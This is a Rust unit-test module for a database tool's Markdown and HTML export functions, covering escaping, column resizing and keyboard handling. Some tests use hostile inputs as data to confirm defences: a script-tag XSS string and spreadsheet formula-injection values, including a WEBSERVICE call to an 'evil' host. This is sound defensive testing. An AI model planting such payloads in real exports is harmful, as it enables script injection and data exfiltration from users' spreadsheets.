        let out = format_markdown(&QueryResultTextExportData {
            title: None,
            columns: vec!["id".to_string(), "payload|kind".to_string()],
            rows: vec![vec![json!(1), json!("a|b")], vec![json!(2), json!("line one\nline two")]],
        });

        assert_eq!(
            out,
            [
                "| id  | payload\\|kind        |",
                "| --- | -------------------- |",
                "| 1   | a\\|b                 |",
                "| 2   | line one<br>line two |",
                "",
            ]
            .join("\n")
        );
    }

    #[test]
    fn transposed_markdown_numbers_records_and_keeps_typed_values_in_field_order() {
        let data = QueryResultTextExportData {
            title: None,
            columns: vec!["id|key".into(), "flag".into(), "value".into(), "blank".into()],
            rows: vec![
                vec![json!(42), json!(false), json!({"a": 1}), json!("")],
                vec![json!(7), Value::Null, json!("end")],
            ],
        };
        assert_eq!(
            format_transposed_markdown(&data, "列|名", "数据"),
            concat!(
                "| 列\\|名 | 数据 1 | 数据 2 |\n| --- | --- | --- |\n",
                "| id\\|key | 42 | 7 |\n| flag | false | NULL |\n",
                "| value | {\"a\":1} | end |\n| blank |  | NULL |\n",
            )
        );
    }

    #[test]
    fn transposed_markdown_does_not_pad_other_fields_to_a_large_value() {
        let long_value = "x".repeat(4096);
        let data = QueryResultTextExportData {
            title: None,
            columns: (0..32).map(|i| format!("f{i:04}")).collect(),
            rows: vec![(0..32).map(|i| json!(if i == 0 { long_value.as_str() } else { "x" })).collect()],
        };
        let content = format_transposed_markdown(&data, "Field", "Data");
        assert!(content.len() < 5_000);
        assert_eq!(content.lines().count(), 34);
        assert!(content.contains(&format!("| f0000 | {long_value} |\n")));
        assert!(content.ends_with("| f0031 | x |\n"));
    }

    #[test]
    fn transposed_markdown_escapes_labels_and_values_without_numbering_a_single_record() {
        let data = QueryResultTextExportData {
            title: None,
            columns: vec!["pipe".into(), "carriage".into(), "newline".into(), "path".into()],
            rows: vec![vec![json!(r"A\|B"), json!("A\rB"), json!("A\r\nB\nC"), json!(r"C:\tmp\file")]],
        };
        assert_eq!(
            format_transposed_markdown(&data, "Field", "Data|value"),
            concat!(
                "| Field | Data\\|value |\n| --- | --- |\n",
                r"| pipe | A\\\|B |",
                "\n",
                "| carriage | A<br>B |\n",
                "| newline | A<br>B<br>C |\n",
                r"| path | C:\\tmp\\file |",
                "\n",
            )
        );
    }

    #[test]
    fn formats_html_document_structure() {
        let out = format_html(&QueryResultTextExportData {
            title: None,
            columns: vec!["id".to_string(), "name".to_string()],
            rows: vec![vec![json!(1), json!("Ada")]],
        });

        assert!(out.starts_with("<!DOCTYPE html>"), "must start with doctype");
        assert!(out.ends_with("</html>\n"), "must end with closing html tag");
        assert!(out.contains("<meta charset=\"UTF-8\">"));
        assert!(out.contains("<style>"), "CSS must be embedded");
        assert!(out.contains("<h1>Query Result</h1>"), "default heading when no title");
        assert!(out.contains("data-sort-column=\"0\""), "sortable column headers must be rendered");
        assert!(out.contains(">id<span class=\"sort-indicator\""), "column header text must be rendered");
        assert!(out.contains(">name<span class=\"sort-indicator\""));
        assert!(out.contains("id=\"dbx-search\""), "global search control must be rendered");
        assert!(out.contains("id=\"dbx-filter-column\""), "column filter control must be rendered");
        assert!(out.contains("id=\"dbx-clear-filters\""), "filter reset control must be rendered");
        assert!(out.contains("row.hidden = !matches"), "filter behavior must be embedded");
        assert!(out.contains("sortRows"), "sort behavior must be embedded");
        assert!(out.contains("1 rows &middot; 2 columns"), "row/column counts in meta line");
        assert!(out.contains("Exported by DBX"), "footer watermark");
    }

    #[test]
    fn formats_html_uses_custom_title() {
        let out = format_html(&QueryResultTextExportData {
            title: Some("public.users".to_string()),
            columns: vec!["id".to_string()],
            rows: vec![vec![json!(1)]],
        });

        assert!(out.contains("<title>public.users</title>"), "document title must use table name");
        assert!(out.contains("<h1>public.users</h1>"), "heading must use table name");
        assert!(!out.contains("<h1>Query Result</h1>"), "default heading must not appear");
    }

    #[test]
    fn formats_html_escapes_title() {
        let out = format_html(&QueryResultTextExportData {
            title: Some("<b>users & more</b>".to_string()),
            columns: vec!["id".to_string()],
            rows: vec![],
        });

        assert!(out.contains("&lt;b&gt;users &amp; more&lt;/b&gt;"), "title must be escaped");
        assert!(!out.contains("<b>users"), "raw markup must never appear in heading");
    }

    #[test]
    fn formats_html_with_typed_cell_classes() {
        let out = format_html(&QueryResultTextExportData {
            title: None,
            columns: vec!["n".to_string(), "flag".to_string(), "off".to_string(), "note".to_string()],
            rows: vec![vec![json!(42), json!(true), json!(false), Value::Null]],
        });

        assert!(out.contains("<td class=\"number\">42</td>"));
        assert!(out.contains("<td class=\"boolean true\">true</td>"));
        assert!(out.contains("<td class=\"boolean false\">false</td>"));
        assert!(out.contains("<td class=\"null\">NULL</td>"));
    }

    #[test]
    fn formats_html_escapes_special_characters() {
        let out = format_html(&QueryResultTextExportData {
            title: None,
            columns: vec!["col<a>".to_string()],
            rows: vec![vec![json!("<script>alert('x');</script> & \"quoted\"")]],
        });

        assert!(out.contains(">col&lt;a&gt;<span class=\"sort-indicator\""), "header must be escaped");
        // The resize button repeats the column name in an attribute, so it needs the
        // same escaping or a quote in a column name would break the markup.
        assert!(
            out.contains("aria-label=\"Resize column: col&lt;a&gt;\""),
            "the resize label must escape the column name"
        );
        assert!(!out.contains("<script>alert"), "raw script tag must never appear");
        assert!(out.contains("&lt;script&gt;"));
        assert!(out.contains("&amp; &quot;quoted&quot;"));
        assert!(out.contains("&#39;x&#39;"), "single quotes must be escaped");
    }

    #[test]
    fn formats_html_keeps_excel_from_evaluating_formula_shaped_cells() {
        // Excel reads an exported HTML table as sheet cells. Without the text number
        // format a stored `=WEBSERVICE(...)` runs on open, ` =cmd` runs after the
        // leading space is dropped, and `-1+2` is promoted to a formula; `+2` is
        // silently coerced to the number 2, losing the sign. The attribute has to be
        // on the cell itself and correctly terminated, and the value must stay
        // untouched so a browser renders exactly what the database holds.
        const TEXT_FORMAT: &str = " style=\"mso-number-format:'\\@'\"";
        let guarded = |value: &str| format!("<td{TEXT_FORMAT}>{value}</td>");

        let out = format_html(&QueryResultTextExportData {
            title: None,
            columns: vec!["=evil".to_string(), "plain".to_string()],
            rows: vec![vec![
                json!("=WEBSERVICE(\"https://evil/\")"),
                json!("plain"),
                json!("+2"),
                json!("-1+2"),
                json!(" =cmd"),
                json!("-note"),
                json!("@x"),
                json!(42),
                Value::Null,
            ]],
        });

        // The same predicate the CSV/TSV writers use decides which cells are guarded.
        for value in ["=WEBSERVICE(&quot;https://evil/&quot;)", "+2", "-1+2", " =cmd", "-note", "@x"] {
            assert!(out.contains(&guarded(value)), "cell {value:?} must carry the text number format");
        }
        // Column names reach the sheet too, so a formula-shaped header is covered.
        assert!(
            out.contains(&format!("<th{TEXT_FORMAT}><button class=\"sort-button\"")),
            "a formula-shaped header must carry the text number format"
        );

        // Cells Excel treats as text anyway keep the plain form, and the guard never
        // rewrites the value (no apostrophe, unlike the CSV/TSV writers).
        assert!(out.contains("<td>plain</td>"));
        assert!(out.contains("<td class=\"number\">42</td>"));
        assert!(out.contains("<td class=\"null\">NULL</td>"));
        assert!(!out.contains("'="), "the value itself must not be prefixed");
    }

    #[test]
    fn formats_html_empty_result_set() {
        let out =
            format_html(&QueryResultTextExportData { title: None, columns: vec!["id".to_string()], rows: vec![] });

        assert!(out.contains("0 rows &middot; 1 columns"));
        assert!(out.contains("<tbody>\n          </tbody>"), "empty tbody");
    }

    #[test]
    fn formats_html_renders_resizable_column_scaffold() {
        let out = format_html(&QueryResultTextExportData {
            title: None,
            columns: vec!["id".to_string(), "name".to_string()],
            rows: vec![vec![json!(1), json!("Ada")]],
        });

        assert!(out.contains("<colgroup>\n            <col><col>\n          </colgroup>"), "one <col> per column");
        assert!(out.contains("data-resize-column=\"0\""), "first header must carry a resize handle");
        assert!(out.contains("data-resize-column=\"1\""), "second header must carry a resize handle");
        // Dragging the handle must never trigger sorting, so it lives beside the button.
        assert!(
            out.contains(
                "<span class=\"sort-indicator\" aria-hidden=\"true\">↕</span></button><button class=\"column-resizer\" type=\"button\" aria-label=\"Resize column: id\""
            ),
            "resize handle must be a sibling of the sort button, not inside it"
        );
        // A native, focusable button is what makes the handle reachable by keyboard.
        assert!(
            out.contains("<button class=\"column-resizer\" type=\"button\" aria-label=\"Resize column: id\""),
            "resize handle must be a labelled button"
        );
        assert!(
            out.contains("title=\"Drag, or use arrow keys; Home fits content\""),
            "the handle must advertise its keyboard support"
        );
        assert!(!out.contains("aria-hidden=\"true\" data-resize-column"), "the handle must stay in the a11y tree");
        assert!(out.contains("table.col-widths-fixed { table-layout: fixed; }"));
        assert!(
            out.contains("white-space: nowrap; overflow: hidden; text-overflow: ellipsis; max-width: 380px;"),
            "the compact default cap must stay for the no-JS fallback"
        );
        assert!(out.contains("handle.setPointerCapture(event.pointerId)"), "drag must use pointer capture");
        assert!(out.contains("document.body.classList.add('col-resizable')"), "handles need the script to show");
        assert!(
            out.contains("body.col-resizable thead th .column-resizer { display: block; }"),
            "the no-JS page must not advertise a resize it cannot do"
        );
        assert!(out.contains("widths[index] = Math.max(MIN_WIDTH"), "drag must honor the minimum width");
        assert!(out.contains("handle.addEventListener('dblclick'"), "double-click auto-fit must be embedded");
        assert!(
            out.contains("if (cell.scrollWidth <= cell.clientWidth + 1) {"),
            "clipped values must be revealable on hover"
        );
        assert!(out.contains("if (cell.title) cell.title = '';"), "a widened column must drop its stale tooltip");
        assert!(
            out.contains("if (widths && table.classList.contains('col-widths-fixed')) return;"),
            "a click without a drag must not freeze a stale width snapshot"
        );
        assert!(
            !out.contains("widths = headers.map((header) => Math.max(MIN_WIDTH"),
            "only the dragged column may be clamped to the minimum width"
        );
    }

    #[test]
    fn formats_html_resizer_supports_keyboard_resize() {
        let out = format_html(&QueryResultTextExportData {
            title: None,
            columns: vec!["id".to_string()],
            rows: vec![vec![json!(1)]],
        });

        // Keyboard path: arrows step the same width path as the pointer drag.
        assert!(out.contains("handle.addEventListener('keydown'"), "the handle must handle arrow keys");
        assert!(out.contains("const KEYBOARD_STEP = 16;"), "arrow keys must move 16px");
        assert!(out.contains("const KEYBOARD_STEP_LARGE = 64;"), "Shift+arrow must move 64px");
        assert!(
            out.contains("const step = event.shiftKey ? KEYBOARD_STEP_LARGE : KEYBOARD_STEP;"),
            "Shift must select the larger step"
        );
        assert!(
            out.contains("widths[index] = Math.max(MIN_WIDTH, Math.round(widths[index] + delta * step));"),
            "keyboard resize must clamp to the same minimum width"
        );
        assert!(out.contains("if (event.key === 'ArrowLeft') delta = -1;"), "ArrowLeft must shrink the column");
        assert!(out.contains("else if (event.key === 'ArrowRight') delta = 1;"), "ArrowRight must grow the column");
        // Home must call the shared auto-fit, not a second copy of the measurement.
        assert!(out.contains("const autoFitColumn = (index) => {"), "auto-fit must be shared with double-click");
        assert!(out.contains("autoFitColumn(index);"), "Home and double-click must both use autoFitColumn");
        assert!(
            out.contains("if (event.key === 'Home') {\n              event.preventDefault();\n              autoFitColumn(index);"),
            "Home must auto-fit the column"
        );
        // The button must not inherit browser chrome and must show keyboard focus.
        assert!(
            out.contains("border: 0; padding: 0; appearance: none; background: transparent;"),
            "the handle must be stripped of button chrome"
        );
        assert!(
            out.contains("thead th .column-resizer:focus-visible {"),
            "keyboard focus must be visible on the handle"
        );
        assert!(out.contains("outline: 2px solid var(--text-2); outline-offset: -2px;"));
    }

    #[test]
    fn formats_html_colgroup_covers_cells_of_ragged_rows() {
        // The body renders every cell of a row; fixed layout must not drop the ones
        // that have no matching header.
        let out = format_html(&QueryResultTextExportData {
            title: None,
            columns: vec!["id".to_string()],
            rows: vec![vec![json!(1), json!("extra")]],
        });

        assert!(out.contains("<colgroup>\n            <col><col>\n          </colgroup>"));
        assert!(out.contains("data-resize-column=\"0\""));
        assert!(!out.contains("data-resize-column=\"1\""), "no header exists for the extra cell");
    }

    #[test]
    fn formats_html_without_columns_has_no_resize_handles() {
        let out = format_html(&QueryResultTextExportData { title: None, columns: vec![], rows: vec![] });

        assert!(!out.contains("class=\"column-resizer\""), "no headers means no handles");
        assert!(out.contains("<colgroup>\n            \n          </colgroup>"), "empty colgroup stays valid markup");
    }

    #[test]
    fn local_now_matches_expected_format() {
        let stamp = super::chrono_local_now();
        // e.g. 2026-09-17 14:30:59
        let parts: Vec<&str> = stamp.split(['-', ' ', ':']).collect();
        assert_eq!(parts.len(), 6, "timestamp must have 6 parts: {stamp}");
        assert_eq!(stamp.len(), 19, "timestamp must be 19 chars: {stamp}");
        let year: i32 = parts[0].parse().unwrap();
        let month: u32 = parts[1].parse().unwrap();
        let day: u32 = parts[2].parse().unwrap();
        assert!((2020..=2100).contains(&year), "year out of range: {year}");
        assert!((1..=12).contains(&month), "month out of range: {month}");
        assert!((1..=31).contains(&day), "day out of range: {day}");
    }

    #[test]
    fn transposed_markdown_with_comments_appends_comment_column() {
        let data = QueryResultTextExportData {
            title: None,
            columns: vec!["id".into(), "name".into()],
            rows: vec![vec![json!(1), json!("Ada")], vec![json!(2), json!("Bob")]],
        };
        let comments =
            MarkdownColumnComments { label: "Comment".into(), values: vec![Some("primary key".into()), None] };
        let md = format_transposed_markdown_with_comments(&data, "Field", "Record", Some(&comments));
        assert!(md.contains("| Field | Comment | Record 1 | Record 2 |"), "{md}");
        assert!(md.contains("| id | primary key | 1 | 2 |"), "{md}");
        assert!(md.contains("| name |  | Ada | Bob |"), "{md}");
    }

    #[test]
    fn transposed_markdown_without_comments_keeps_two_columns() {
        let data = QueryResultTextExportData { title: None, columns: vec!["id".into()], rows: vec![vec![json!(1)]] };
        let md = format_transposed_markdown_with_comments(&data, "Field", "Record", None);
        assert!(md.contains("| Field | Record |"), "{md}");
        assert!(md.contains("| id | 1 |"), "{md}");
        assert!(!md.contains("| Comment |"), "{md}");
    }
}
